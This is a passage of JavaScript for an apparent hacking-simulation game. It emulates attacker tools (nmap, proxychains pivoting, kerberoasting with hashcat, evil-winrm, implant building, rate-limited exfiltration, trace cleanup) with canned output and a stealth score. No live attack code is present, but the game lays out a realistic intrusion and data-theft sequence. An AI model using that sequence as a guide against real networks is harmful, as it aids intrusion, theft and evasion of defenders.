        var x = run({ host: 'edge', user: 'telemetry', cwd: TELE }, inj.replace(/\$\{IFS\}|\$IFS(\$9)?/g, ' ')); return res('200 OK', (x.o + (x.e ? '\n' + x.e : '')).trim());
      }
      return res('404 Not Found', '{"error":"not found"}');
    }

    /* ── void (the player's machine) ── */
    function reach(c, h) { return /^(172\.16\.50\.|buda-)/i.test(h || '') && !(c.proxy && S.f.tunnel) ? T('no route to host ', 'sin ruta al host ') + h : ''; }
    function hostOf(h) { h = (h || '').toLowerCase(); return h === FS || /^buda-fs01/.test(h) ? 'fs' : h === DC || /^buda-dc01/.test(h) ? 'dc' : ''; }
    function login(u, p) {
      u = (u || '').replace(/^.*[\\\/]/, '').toLowerCase();
      if ((u === 'svc_mirror' && p === S.v.mirrorPass) || (u === 'svc_deploy' && p === S.v.deployPass)) return u;
      if (u === 'svc_backup_da') heat(40, T('canary account used', 'cuenta cebo utilizada'), 'badge'); else heat(7, T('failed domain logon: ', 'inicio de sesión de dominio fallido: ') + u, 'login');
      return '';
    }
    var VOID = {
      nmap: function (c, a) {
        var s = a.join(' '), h = rest(a, ['-p', '-oN', '-oA', '-oG', '--min-rate', '--top-ports', '--open'].slice(0, 6))[0];
        var tm = (s.match(/-T\s?([0-5])/) || [])[1], rate = +(flag(a, ['--min-rate']) || 0), p = flag(a, ['-p']) || (s.match(/(?:^|\s)-p(\d[\d,-]*)/) || [])[1], full = a.indexOf('-p-') > -1 || p === '-' || p === '1-65535';
        if (!h) return usage('nmap'); tm = tm === undefined ? 3 : +tm;
        var w = reach(c, h), hn = hostOf(h), tbl; if (w) return { e: 'nmap: ' + w };
        if (hn) {
          if (/-sS/.test(s)) return { e: T('nmap: raw SYN packets cannot travel through a SOCKS proxy. Use -sT', 'nmap: los paquetes SYN no viajan por un proxy SOCKS. Usa -sT') };
          tbl = hn === 'fs' ? [[80, 'http'], [135, 'msrpc'], [445, 'microsoft-ds'], [5985, 'wsman']] : [[53, 'domain'], [88, 'kerberos-sec'], [389, 'ldap'], [445, 'microsoft-ds']];
        } else if (h === EDGE || h === 'edge.buda-sys.void') tbl = [[22, 'ssh'], [80, 'http'], [S.v.port, 'unknown']];
        else return { o: T('Host seems down.', 'El host parece apagado.') };
        var list = p && !full ? p.split(',').map(function (x) { var r = x.split('-').map(Number); return r.length > 1 ? r : [r[0], r[0]]; }) : null;
        var range = list ? list.reduce(function (n, r) { return n + r[1] - r[0] + 1; }, 0) : full ? 65535 : 1000;
        var n = (tm >= 5 || rate > 1000) ? 22 : (tm === 4 || a.indexOf('-A') > -1) ? 14 : tm === 3 ? 7 : 1; if (range < 50) n = Math.min(n, 2);
        heat(n, T('IDS: port scan', 'IDS: escaneo de puertos') + (n > 10 ? T(' (aggressive)', ' (agresivo)') : ''), 'scan');
        pass(tm <= 2 && range > 1000 ? 2400 : 30);
        var hit = tbl.filter(function (x) { return list ? list.some(function (r) { return x[0] >= r[0] && x[0] <= r[1]; }) : full || x[0] < 10000; });
        if (hit.some(function (x) { return x[0] === S.v.port; })) S.f.found = 1;
        return { o: 'Nmap scan report for ' + h + '\nPORT       STATE SERVICE\n' + hit.map(function (x) { return pad(x[0] + '/tcp', 11) + 'open  ' + x[1]; }).join('\n') };
      },
      curl: function (c, a) {
        var vals = ['-H', '-X', '-o', '-d', '-A', '-b', '-u', '--url', '--header'], url = flag(a, ['--url']) || rest(a, vals)[0], h = {}, fl = '';
        for (var i = 0; i < a.length; i++) { if (a[i] === '-H' || a[i] === '--header') { var k = (a[i + 1] || '').split(/:\s*/); h[k.shift().toLowerCase()] = k.join(':'); } if (vals.indexOf(a[i]) > -1) i++; else if (/^-\w+$/.test(a[i])) fl += a[i]; }
        if (!url) return usage('curl'); if (/^https:/.test(url)) return { e: T('curl: (7) connection refused', 'curl: (7) conexión rechazada') };
        var us = (flag(a, ['-u']) || '').split(':'), r = http(url, h, { proxy: c.proxy, user: us.shift(), pass: us.join(':') }); if (r.e) return r;
        var hd = 'HTTP/1.1 ' + r.s + '\nServer: ' + r.h + '\n';
        return { o: /I/.test(fl) ? hd : /i/.test(fl) ? hd + '\n' + r.b : r.b };
      },
      gobuster: function (c, a) { var u = flag(a, ['-u']); if (!u) return usage('gobuster'); if (u.indexOf(EDGE) < 0 && u.indexOf('edge.buda') < 0) return { e: T('unreachable', 'inalcanzable') }; heat(18, T('IDS: directory brute force', 'IDS: fuerza bruta de directorios'), 'brute'); return { o: u.indexOf(':' + S.v.port) > -1 ? '/api   (Status: 200)' : '/robots.txt     (Status: 200)\n/changelog.txt  (Status: 200)' }; },
      jwtool: function (c, a) {
        if (a[0] === 'decode') { try { var t = a[1].split('.'); return { o: unb64u(t[0]) + '\n' + unb64u(t[1]) }; } catch (x) { return { e: T('not a token', 'no es un token') }; } }
        var sec = flag(a, ['--secret']), cl = {}; if (a[0] !== 'sign' || !sec) return usage('jwtool');
        a.forEach(function (x, i) { if (x === '--claim') { var kv = (a[i + 1] || '').split('='); cl[kv.shift()] = kv.join('='); } });
        return { o: signJwt(sec, cl) };
      },
      nc: function (c, a) { var m = a.join(' ').match(/-\w*l.*?(\d+)\s*$/); if (!m) return usage('nc'); S.f.listen = +m[1]; return { o: 'listening on [any] ' + m[1] + T(' ... (in the background)', ' ... (en segundo plano)') }; },
      ssh: function (c, a) {
        var who = (rest(a, ['-i', '-D', '-p', '-o', '-L', '-R'])[0] || '').split('@'), k = flag(a, ['-i']), d = flag(a, ['-D']);
        if (who.length !== 2) return usage('ssh'); if (who[1] !== EDGE && who[1] !== 'edge.buda-sys.void') return { e: 'ssh: ' + T('no route to host', 'sin ruta al host') };
        if (!k) { heat(5, T('ssh without key', 'ssh sin clave'), 'nokey'); return { e: 'Permission denied (publickey).' }; }
        var r = read(c, k); if (r.e) return { e: 'ssh: ' + r.e };
        if (!/00$/.test(r.n.m)) return { e: T('WARNING: UNPROTECTED PRIVATE KEY FILE! Permissions 0', 'AVISO: ¡CLAVE PRIVADA DESPROTEGIDA! Permisos 0') + r.n.m + T(' are too open. Key ignored.', ' demasiado abiertos. Clave ignorada.') };
        if (who[0] !== 'mirror' || r.o.indexOf(S.v.key) < 0) { heat(6, T('ssh rejected: ', 'ssh rechazado: ') + who[0], 'badkey'); return { e: 'Permission denied (publickey).' }; }
        if (d) { S.f.tunnel = 1; say('[+] SOCKS5 127.0.0.1:1080 -> edge -> 172.16.50.0/24', 'ok'); }
        if (!a.some(function (x) { return /^-[a-zA-Z]*N/.test(x); })) open('edge', 'mirror', '/home/mirror');
        if (d) advance(4); return {};
      },
      proxychains: function (c, a, i) {
        a = a.filter(function (x) { return x !== '-q'; }); if (!a.length) return usage('proxychains');
        if (!S.f.tunnel) return { e: T('[proxychains] no SOCKS server at 127.0.0.1:1080', '[proxychains] no hay servidor SOCKS en 127.0.0.1:1080') };
        c.proxy = 1; try { return call(c, a, i); } finally { delete c.proxy; }
      },
      nxc: function (c, a) {
        var pr = a[0], h = a[1], u = flag(a, ['-u']), p = flag(a, ['-p']); if (!pr || !h || !u || p === undefined) return usage('nxc');
        var w = reach(c, h); if (w) return { e: w }; var hn = hostOf(h); if (!hn) return { e: T('host not found', 'host no encontrado') };
        var pre = pr.toUpperCase() + '  ' + (hn === 'fs' ? FS + '  BUDA-FS01' : DC + '  BUDA-DC01') + '  ', who = login(u, p);
        if (!who) return { o: pre + '[-] buda.void\\' + u + ' STATUS_LOGON_FAILURE' };
        var o = pre + '[+] buda.void\\' + who + (pr === 'winrm' && who === 'svc_deploy' && hn === 'fs' ? ' (Pwn3d!)' : '');
        if (a.indexOf('--shares') > -1) o += '\n' + pre + (hn === 'fs' ? ['Deploy   READ', 'Vault$   -', 'IPC$     READ'] : ['SYSVOL   READ', 'NETLOGON READ']).join('\n' + pre);
        return { o: o };
      },
      smbclient: function (c, a) {
        var t = (rest(a, ['-U', '-c', '-W'])[0] || '').replace(/\\/g, '/').match(/^\/\/([^\/]+)\/(.+?)\/?$/), u = (flag(a, ['-U']) || '').split('%'), cmd = flag(a, ['-c']);
        if (!t || u.length < 2 || !cmd) return usage('smbclient'); var w = reach(c, t[1]); if (w) return { e: w };
        if (hostOf(t[1]) !== 'fs') return { e: 'NT_STATUS_BAD_NETWORK_NAME' }; if (!login(u.shift(), u.join('%'))) return { e: 'NT_STATUS_LOGON_FAILURE' };
        if (/^vault\$?$/i.test(t[2])) { heat(10, T('access denied on Vault$', 'acceso denegado en Vault$'), 'vault'); return { e: 'NT_STATUS_ACCESS_DENIED' }; }
        if (!/^deploy$/i.test(t[2])) return { e: 'NT_STATUS_BAD_NETWORK_NAME' };
        if (/^(ls|dir)/.test(cmd)) return { o: '  onboarding.txt      A    312' };
        if (/^(get|more)\s+onboarding\.txt/.test(cmd)) {
          var we = write(c, 'onboarding.txt', onboarding());
          return we ? { e: we } : { o: T('saved: ', 'guardado: ') + 'onboarding.txt' };
        }
        return { e: 'NT_STATUS_OBJECT_NAME_NOT_FOUND' };
      },
      'impacket-GetUserSPNs': function (c, a) {
        var id = (rest(a, ['-dc-ip', '-request-user', '-outputfile', '-dc-host'])[0] || '').match(/^([^\/]+)\/([^:]+):(.+)$/), ip = flag(a, ['-dc-ip', '-dc-host']), ru = flag(a, ['-request-user']), of = flag(a, ['-outputfile']);
        if (!id || !ip) return usage('impacket-GetUserSPNs'); var w = reach(c, ip); if (w) return { e: w };
        if (hostOf(ip) !== 'dc') return { e: T('Kerberos SessionError: KDC unreachable', 'Kerberos SessionError: KDC inalcanzable') }; if (!login(id[2], id[3])) return { e: 'KDC_ERR_PREAUTH_FAILED' };
        var o = 'ServicePrincipalName      Name           MemberOf        PasswordLastSet  LastLogon\n------------------------  -------------  --------------  ---------------  ----------\nMSSQL/buda-old.buda.void  svc_backup_da  Domain Admins   2019-01-01       <never>\nHTTP/deploy.buda.void     svc_deploy     Deploy-Ops      ' + S.v.year + '-03-14       ' + T('today', 'hoy');
        var want = ru ? [ru.toLowerCase()] : a.indexOf('-request') > -1 ? ['svc_backup_da', 'svc_deploy'] : [];
        if (want.indexOf('svc_backup_da') > -1) heat(40, T('ticket requested for a canary account', 'ticket pedido para una cuenta cebo'), 'cerberus');
        else if (want[0] === 'svc_deploy') heat(3, T('RC4 ticket request', 'petición de ticket RC4'), 'rc4');
        var hs = want.filter(function (x) { return /^svc_(deploy|backup_da)$/.test(x); }).map(function (x) { return '$krb5tgs$23$*' + x + '$BUDA.VOID*$' + (x === 'svc_deploy' ? S.v.tgs : rev(S.v.tgs)); }).join('\n');
        if (hs && of) { var we = write(c, of, hs + '\n'); return we ? { e: we } : { o: o + '\n[+] -> ' + of }; }
        return { o: o + (hs ? '\n\n' + hs : '') };
      },
      cewl: function (c, a) {
        var u = rest(a, ['-w', '-d', '-m'])[0], f = flag(a, ['-w']), seen = {}; if (!u) return usage('cewl'); var r = http(u, {}); if (r.e) return r;
        var ws = (r.b.replace(/<[^>]+>/g, ' ').match(/[A-Za-z]{4,}/g) || []).filter(function (x) { return !own(seen, x) && (seen[x] = 1); }).join('\n') + '\n';
        if (!f) return { o: ws }; var e = write(c, f, ws); return e ? { e: e } : { o: lines(ws).length + T(' words -> ', ' palabras -> ') + f };
      },
      hashcat: function (c, a) {
        var m = flag(a, ['-m']), mode = flag(a, ['-a']) || '0', r = rest(a, ['-m', '-a', '-r', '-o']); if (r.length < 2) return usage('hashcat');
        var h = read(c, r[0]); if (h.e) return { e: h.e }; var w = read(c, r[1]); if (w.e) return { e: w.e };
        if (m !== '13100') return { e: T('No hashes loaded: wrong mode for this hash.', 'No se cargó ningún hash: modo incorrecto para este hash.') };
        pass(60);
        var pw = S.v.deployPass, mask = (r[2] || '').match(/\?[dlusa]|./g) || [];
        var ok = h.o.indexOf(S.v.tgs) > -1 && lines(w.o).some(function (x) {
          if (mode === '0') return x === pw;
          if (mode !== '6' || !x || pw.indexOf(x) !== 0) return false;
          var t = pw.slice(x.length);
          return mask.length === t.length && mask.every(function (z, i) { var re = own(MASK, z); return re ? re.test(t[i]) : z === t[i]; });
        });
        return { o: ok ? '$krb5tgs$23$*svc_deploy$...:' + pw + '\nStatus: Cracked' : 'Status: Exhausted' };
      },
      'evil-winrm': function (c, a) {
        var h = flag(a, ['-i']), u = flag(a, ['-u']), p = flag(a, ['-p']); if (!h || !u || !p) return usage('evil-winrm'); var w = reach(c, h); if (w) return { e: w };
        var who = login(u, p); if (!who) return { e: 'WinRM::WinRMAuthorizationError' };
        if (hostOf(h) !== 'fs' || who !== 'svc_deploy') { heat(8, T('WinRM denied: ', 'WinRM denegado: ') + who, 'winrm'); return { e: 'WinRM::WinRMAuthorizationError' }; }
        open('fs01', 'svc_deploy', 'C:\\Users\\svc_deploy\\Documents'); advance(5); return {};
      },
      forge: function (c, a) {
        var im = { format: flag(a, ['--format']), name: flag(a, ['--name']), export: flag(a, ['--export']), channel: flag(a, ['--channel']), pipe: flag(a, ['--pipe']), sleep: parseInt(flag(a, ['--sleep']), 10), jitter: parseInt(flag(a, ['--jitter']), 10) };
        if (a[0] !== 'build' || !im.name || !/^(exe|dll)$/.test(im.format || '') || !/^(https|dns|smb)$/.test(im.channel || '') || isNaN(im.sleep) || isNaN(im.jitter)) return usage('forge');
        var e = write(c, im.name, 'SIMULATED-IMPLANT ' + JSON.stringify(im) + '\n'); if (e) return { e: e };
        node(c, norm(c, im.name)).imp = im; return { o: '[forge] ' + im.name + '  ' + im.format + ' / ' + im.channel + (im.pipe ? ':' + im.pipe : '') + ' / ' + im.sleep + 's ±' + im.jitter + '%' };
      },
      loot: function () { return { e: T('loot runs on a compromised host', 'loot se usa en un host comprometido') }; },
      ip: function () { return { o: '1: lo    127.0.0.1/8\n2: tun0  ' + ME + '/24' }; }
    };
    VOID.netexec = VOID.crackmapexec = VOID.nxc; VOID['GetUserSPNs.py'] = VOID['impacket-GetUserSPNs']; VOID.ffuf = VOID.gobuster; VOID.ncat = VOID.nc; VOID.proxychains4 = VOID.proxychains; VOID.ifconfig = VOID.ip;

    /* ── fs01 (Windows target) ── */
    var WDENY = function () { return { e: T('Access is denied.', 'Acceso denegado.') }; };
    var WIN = {
      whoami: function (c) { return { o: c.user === 'SYSTEM' ? 'nt authority\\system' : 'buda\\' + c.user }; },
      hostname: function () { return { o: 'BUDA-FS01' }; },
      ipconfig: function () { return { o: 'IPv4 Address . . . : ' + FS + '\nDefault Gateway  . :' }; },
      pwd: function (c) { return { o: c.cwd }; },
      cd: function (c, a) { var p = norm(c, a[0] || c.cwd); if (!isDir(c, p)) return { e: T('Cannot find path ', 'No se encuentra la ruta ') + p }; if (!can(c, p, 4)) return WDENY(); c.cwd = p; return {}; },
      dir: function (c, a) {
        var p = norm(c, a.filter(function (x) { return !/^[-\/]/.test(x); })[0] || c.cwd); if (!can(c, p, 4)) return WDENY();
        if (!isDir(c, p)) return node(c, p) ? { o: base(p) } : { e: T('Cannot find path ', 'No se encuentra la ruta ') + p };
        return { o: kids(c, p).map(function (k) { var n = node(c, p + '\\' + k); return !n || n.d ? '<DIR>         ' + k : pad((n.kb || 1) + ' KB', 14) + k; }).join('\n') };
      },
      type: function (c, a) { return a[0] ? read(c, a[0]) : { e: 'type <file>' }; },
      findstr: function (c, a, i) { var r = a.filter(function (x) { return x[0] !== '/'; }), re; try { re = new RegExp(r[0], 'i'); } catch (x) { return { e: 'findstr: ?' }; } var t = r[1] ? read(c, r[1]) : { o: i || '' }; return t.e ? t : { o: lines(t.o).filter(function (l) { return re.test(l); }).join('\n') }; },
      tasklist: function () { return { o: 'lsass.exe          672   SYSTEM  [protected]\nlotus-eye.exe     1188   SYSTEM  [protected]\nsvchost.exe       1420\nwsmprovhost.exe   4012   svc_deploy' }; },
      schtasks: function () { return { o: 'TaskName       Run As   Every   Action\nLotusUpdater   SYSTEM   5 min   ' + LOTUS + '\\updater.exe' }; },
      icacls: function (c, a) {
        if (!a[0]) return usage('icacls');
        return { o: a.map(function (x) { var p = norm(c, x), n = node(c, p); if (!can(c, p, 4)) return x + '  ' + WDENY().e; if (!n) return x + '  BUILTIN\\Users:(RX)'; return base(p) + '  ' + n.acl + (n.canary ? '  Everyone:(AUDIT)(R,W)' : ''); }).join('\n') };
      },
      upload: function (c, a) {
        if (a.length < 2) return usage('upload'); var r = read({ host: 'void', user: 'ghost', cwd: '/home/ghost' }, a[0]); if (r.e) return { e: 'upload: ' + r.e };
        var d = norm(c, a[1]); if (isDir(c, d)) d += '\\' + base(r.p); var w = write(c, d, r.o); if (w) return { e: 'upload: ' + w };
        d = norm(c, d);
        if (r.n.imp) { if (r.n.imp.format === 'exe') { delete S.fs.fs01[d]; heat(20, T('LOTUS-EYE: unsigned exe quarantined', 'LOTUS-EYE: exe sin firma en cuarentena'), 'jar'); return { e: T('file quarantined', 'archivo en cuarentena') }; } S.fs.fs01[d].imp = r.n.imp; }
        return { o: '-> ' + d };
      },
      del: function (c, a) {
        var p = norm(c, a[0] || ''), n = node(c, p); if (!can(c, p, 4)) return WDENY(); if (!n || n.d) return { e: T('File not found', 'Archivo no encontrado') };
        if (n.canary) heat(40, T('canary file touched: ', 'archivo cebo tocado: ') + base(p), 'canary');
        if (n.sys || !/svc_deploy/.test(n.acl)) return { e: T('Protected. Copy it, do not break it.', 'Protegido. Cópialo, no lo rompas.') };
        delete S.fs.fs01[p]; return {};
      },
      sleep: function (c, a) { var n = parseInt(a.filter(function (x) { return /^\d+$/.test(x); })[0], 10); if (!n) return usage('sleep'); pass(n); return { o: '... ' + n + 's' }; },
      echo: function (c, a) { return { o: a.join(' ') + '\n' }; },
      loot: lootCmd,
      exfil: function (c, a) {
        var f = rest(a, ['--via', '--rate'])[0], via = flag(a, ['--via']), rate = parseInt(flag(a, ['--rate']), 10); if (!f || !via || !(rate > 0)) return usage('exfil');
        if (c.user !== 'SYSTEM') return WDENY();
        if (!/^(pipe|smb)$/.test(via)) { heat(25, T('LOTUS-EYE: outbound traffic from fs01', 'LOTUS-EYE: tráfico saliente desde fs01'), 'out'); return { e: T('blocked', 'bloqueado') }; }
        var r = read(c, f); if (r.e) return { e: r.e }; if (!r.n.sys || r.n.canary) return { e: T('worthless copy', 'copia sin valor') };
        if (rate > S.v.dlp) { heat(25, 'DLP: ' + rate + ' KB/min', 'dlp'); return { e: T('transfer cut', 'transferencia cortada') }; }
        var min = Math.ceil(r.n.kb / rate); S.clock += min * 60; S.f['x_' + base(r.p)] = 1;
        S.fs.void['/home/ghost/loot/' + base(r.p)] = { c: '[' + r.n.kb + ' KB] ' + L(r.n.c), o: 'ghost', m: '600' };
        return { o: '[████████████████████████] ' + base(r.p) + '  ' + min + ' min' };
      },
      lockdown: function (c, a) {
        var f = rest(a, ['--exclude'])[0], ex = (flag(a, ['--exclude']) || '').toLowerCase().split(',').map(function (x) { return base(x.trim()); }); if (!f) return usage('lockdown');
        if (c.user !== 'SYSTEM') return WDENY(); if (norm(c, f) !== VAULT) return { e: T('Only the vault matters.', 'Solo importa la bóveda.') };
        if (!S.f['x_lotus_core.db'] || !S.f['x_identity_map.csv']) { koan(T('Lock it now and we lose it too. Copy everything real first.', 'Si la cierras ahora, nosotros también lo perdemos. Copia primero todo lo real.')); return {}; }
        var hit = kids(c, VAULT).filter(function (k) { return node(c, VAULT + '\\' + k).canary && ex.indexOf(k.toLowerCase()) < 0; });
        if (hit.length) { heat(30 * hit.length, T('canaries modified: ', 'cebos modificados: ') + hit.length, 'alarm'); return { e: T('lockdown aborted', 'cierre abortado') }; }
        S.f.locked = 1; say('[+] ' + T('vault sealed. Nobody heard it close.', 'bóveda sellada. Nadie la oyó cerrarse.'), 'ok'); koan(T('Anything left behind on edge? Clean it. Then:  disconnect', '¿Dejaste algo en edge? Límpialo. Después:  disconnect')); return {};
      }
    };
    WIN.ls = WIN.gci = WIN['get-childitem'] = WIN.dir; WIN.cat = WIN.gc = WIN['get-content'] = WIN.type; WIN.ps = WIN['get-process'] = WIN.tasklist;
    WIN['get-scheduledtask'] = WIN.schtasks; WIN['get-acl'] = WIN.icacls; WIN.rm = WIN['remove-item'] = WIN.del; WIN['start-sleep'] = WIN.sleep; WIN.download = WIN.loot; WIN['select-string'] = WIN.findstr;

    /* ── Ending ── */
    function finish() {
      var left = spoolJunk().slice(0, 1).map(function (j) { return 'edge:' + SPOOL + '/' + j; }), e = S.fs.edge;
      Object.keys(e).forEach(function (k) { if (k !== '/usr/local/bin/lotus-diag' && !e[k].d && e[k].m.length === 4 && (+e[k].m[0] & 4)) left.push('edge:' + k + ' (SUID)'); });
      S.f.done = 1; S.ended = Date.now(); S.left = left; S.cur = 0;
      S.score = Math.max(0, 1000 - S.heat * 3 - S.burns * 120 - S.hints * 25 - left.length * 60);
      S.rank = S.score >= 900 ? 'GHOST' : S.score >= 700 ? 'SHADOW' : S.score >= 400 ? 'INTRUDER' : 'NOISE';
    }

    function cur() { return S.sess[S.cur]; }
    function act(fn) {
      out = []; S.checkpoint = 0;
      if (!S.f.done) {
        fn();
        if (S.f.found) advance(1);
        if (burned) burn(); else if (S.checkpoint) S.snap = snapshot(S);
      }
      return out;
    }
    return {
      state: S, stages: STAGES, L: L,
      prompt: function () {
        var c = cur(), h = home(c);
        if (isWin(c)) return 'PS ' + c.cwd + '>';
        return c.user + '@' + c.host + ':' + (c.cwd === h || c.cwd.indexOf(h + '/') === 0 ? '~' + c.cwd.slice(h.length) : c.cwd) + (c.user === 'root' ? '#' : '$');
      },
      exec: function (line) {
        return act(function () {
          if (!line.trim()) return;
          var r = run(cur(), line.trim().slice(0, 2000)), side = out; out = [];
          if (r.o) lines(r.o).forEach(function (l) { say(l); });
          if (r.e) lines(r.e).forEach(function (l) { say(l, 'err'); });
          out = out.concat(side);
        });
      },
      /* Same simulated servers, seen from the in-game browser */
      browse: function (url, opt) {
        var res, rows = act(function () { res = http(String(url).slice(0, 2000), opt.token ? { authorization: 'Bearer ' + opt.token } : {}, opt); });
        return { res: res || { e: '-' }, rows: rows };
      },
      huntFail: function () { return act(function () { if (S.hunt) { S.hunt = 0; heat(20, T('Kristal finished her trace', 'Kristal completó su rastreo'), 'trace'); } }); },
      sign: signJwt,
      complete: function (text) {
        var c = cur(), m = text.match(/^(.*?)([^\s'"|;&>]*)$/), head = m[1], w = m[2], pool;
        if (!head.trim() || /[|;&]\s*$/.test(head) || /^\s*(proxychains|man)\s+$/.test(head)) pool = toolsOf(c).concat(Object.keys(META));
        else {
          var i = Math.max(w.lastIndexOf('/'), w.lastIndexOf('\\')), d = w.slice(0, i + 1), p = norm(c, d || '.');
          pool = can(c, p, 4) ? kids(c, p).map(function (k) { return d + k + (isDir(c, (p === '/' ? '' : p) + sep(c) + k) ? sep(c) : ''); }) : [];
        }
        var hit = pool.filter(function (x, i) { return x.toLowerCase().indexOf(w.toLowerCase()) === 0 && pool.indexOf(x) === i; }).sort();
        if (!hit.length) return { text: text, options: [] };
        var pre = hit[0]; hit.forEach(function (h) { while (h.toLowerCase().indexOf(pre.toLowerCase()) !== 0) pre = pre.slice(0, -1); });
        return { text: head + pre + (hit.length === 1 && !/[\\\/]$/.test(pre) ? ' ' : ''), options: hit.length > 1 ? hit : [] };
      }
    };
  }

  root.BudaSim = { create: create, VERSION: VERSION };
  if (typeof module !== 'undefined' && module.exports) module.exports = root.BudaSim;
})(typeof window !== 'undefined' ? window : globalThis);
